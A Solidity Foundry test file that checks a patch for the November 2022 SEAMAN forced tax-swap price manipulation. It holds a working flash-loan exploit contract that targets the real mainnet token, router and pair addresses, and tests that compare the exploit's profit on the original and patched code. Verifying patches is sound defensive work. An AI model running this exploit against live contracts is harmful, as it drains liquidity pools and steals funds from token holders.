// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SEAMAN (Nov 2022) forced tax-swap price manipulation.
//
// The fix (patch/fix.diff): SEAMAN's _transfer hook converts the accumulated tax into
// GVC (swapAndLiquifyV3/V1) at most once per block (`lastSwapBlock`), and both
// conversion functions become private, so an outsider can no longer make the contract
// market-buy GVC 20 times inside one transaction. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/SEAMAN.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched"
// mode.
//
// Run: _shared/run_poc.sh 2022-11-SEAMAN_exp --match-path test/SEAMAN_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IRouterMin {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDVMMin {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPairMin {
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface ISEAMANMin {
    function hAmount() external view returns (uint256);
    function hTokenAmount() external view returns (uint256);
    function lpAmount() external view returns (uint256);
    function lpTokenAmount() external view returns (uint256);
}

IERC20Min constant USDT = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
IERC20Min constant SEAMAN = IERC20Min(0x6bc9b4976ba6f8C9574326375204eE469993D038);
IERC20Min constant GVC = IERC20Min(0xDB95FBc5532eEb43DeEd56c8dc050c930e31017e);
IRouterMin constant ROUTER = IRouterMin(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant DODO = 0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A;
address constant PAIR = 0x6637914482670f91F43025802b6755F27050b0a6; // SEAMAN/USDT
address constant GVC_PAIR = 0x84D26aD5f7d12Ae783fee433fD0D2b2B1A7e9260; // USDT/GVC

/// The DeFiHackLabs attack from test/SEAMAN_exp.sol (inline in the test contract there),
/// moved into its own contract so it can run against both versions. Same calls, same
/// constants, same order as the original DPPFlashLoanCall.
contract SEAMANAttacker {
    function run() external {
        IDVMMin(DODO).flashLoan(0, 800_000 * 1e18, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        _manipulate();
        USDT.transfer(DODO, 800_000 * 1e18);
    }

    function _manipulate() internal {
        USDT.approve(address(ROUTER), type(uint256).max);
        _swap(address(USDT), address(SEAMAN), 10 * 1e9); // dust SEAMAN to ping the pair with
        _swap(address(USDT), address(GVC), 500_000 * 1e18); // front-run: buy GVC
        for (uint256 i = 0; i < 20; i++) {
            SEAMAN.transfer(PAIR, 1); // force the contract's GVC buy
        }
        GVC.approve(address(ROUTER), type(uint256).max);
        _swap(address(GVC), address(USDT), GVC.balanceOf(address(this))); // dump
    }

    function _swap(address a, address b, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract SEAMANPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x6bc9b4976ba6f8c9574326375204ee469993d038.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_467_515);
        vm.label(address(SEAMAN), "SEAMAN");
        vm.label(address(GVC), "GVC");
        vm.label(address(USDT), "USDT");
        vm.label(PAIR, "SEAMAN/USDT pair");
        vm.label(GVC_PAIR, "USDT/GVC pair");
        vm.label(DODO, "DODO DPP");
    }

    function _applyPatch() internal {
        vm.etch(address(SEAMAN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _gvcPoolUsdt() internal view returns (uint256 usdtReserve) {
        (uint112 r0,,) = IPairMin(GVC_PAIR).getReserves(); // token0 = USDT
        usdtReserve = r0;
    }

    function _converted() internal view returns (uint256) {
        ISEAMANMin s = ISEAMANMin(address(SEAMAN));
        return s.hTokenAmount() + s.lpTokenAmount(); // SEAMAN tax already sold into GVC
    }

    /// Control: on the original code the 20 one-wei transfers force 20 conversions and the
    /// attack nets ~7,781.78 USDT from the USDT/GVC pool.
    function test_vulnerable_exploitProfits() public {
        uint256 poolBefore = _gvcPoolUsdt();
        uint256 convBefore = _converted();
        SEAMANAttacker attacker = new SEAMANAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: SEAMAN tax force-sold into GVC", _converted() - convBefore, 18);
        emit log_named_decimal_uint("vulnerable: USDT/GVC pool USDT before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: USDT/GVC pool USDT after", _gvcPoolUsdt(), 18);
        assertGt(profit, 7_700 * 1e18, "vulnerable SEAMAN should be exploitable");
    }

    /// Patched: the same flash-loan attack runs to the end, but only the first of the 20
    /// one-wei transfers converts tax into GVC. Without the 19 extra forced buys the GVC
    /// round trip pays back almost exactly what it cost: 7.45 USDT instead of 7,781.78.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 convBefore = _converted();
        SEAMANAttacker attacker = new SEAMANAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        uint256 converted = _converted() - convBefore;
        emit log_named_decimal_uint("patched: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("patched: SEAMAN tax force-sold into GVC", converted, 18);
        // One conversion: at most 5 x (pair SEAMAN balance / 10000) per bucket, i.e. the
        // 9,480,988.98 SEAMAN chunk of the first trigger, not 20 of them.
        assertEq(converted, 9_480_988_980_507_858_741_121_000, "exactly one conversion in the tx");
        assertLt(profit, 7.45 ether, "the 20x pump is gone: residual < 7.45 USDT (was 7,781.78)");
    }

    /// The patch keeps the tax conversion working for honest sells: the first sell in a block
    /// converts, a second sell in the same block does not, the next block converts again.
    function test_patched_sellsStillConvertOncePerBlock() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(USDT), alice, 40 * 1e18); // below uAmountThres (50 USDT): a plain buy

        vm.startPrank(alice);
        USDT.approve(address(ROUTER), type(uint256).max);
        SEAMAN.approve(address(ROUTER), type(uint256).max);
        address[] memory buy = new address[](2);
        buy[0] = address(USDT);
        buy[1] = address(SEAMAN);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(40 * 1e18, 0, buy, alice, block.timestamp);
        vm.stopPrank();
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);

        uint256 lot = SEAMAN.balanceOf(alice) / 4;
        assertGt(lot, 0, "alice bought SEAMAN");

        // Sell 1: converts tax into GVC.
        uint256 c0 = _converted();
        uint256 g0 = GVC.balanceOf(address(SEAMAN));
        uint256 u0 = USDT.balanceOf(alice);
        _sell(alice, lot);
        uint256 c1 = _converted();
        assertGt(c1, c0, "first sell in the block converts tax into GVC");
        assertGt(GVC.balanceOf(address(SEAMAN)), g0, "SEAMAN received GVC");
        assertGt(USDT.balanceOf(alice), u0, "alice was paid USDT");

        // Sell 2, same block: the sell goes through, no second conversion.
        uint256 u1 = USDT.balanceOf(alice);
        _sell(alice, lot);
        assertEq(_converted(), c1, "no second conversion in the same block");
        assertGt(USDT.balanceOf(alice), u1, "second sell still paid out");

        // Next block: converts again.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        _sell(alice, lot);
        assertGt(_converted(), c1, "next block converts again");

        // The conversion functions are no longer reachable from outside.
        (bool ok3,) = address(SEAMAN).call(abi.encodeWithSignature("swapAndLiquifyV3()"));
        (bool ok1,) = address(SEAMAN).call(abi.encodeWithSignature("swapAndLiquifyV1()"));
        assertFalse(ok3, "swapAndLiquifyV3 is private");
        assertFalse(ok1, "swapAndLiquifyV1 is private");
    }

    function _sell(address who, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = address(SEAMAN);
        path[1] = address(USDT);
        vm.prank(who);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, who, block.timestamp);
    }
}
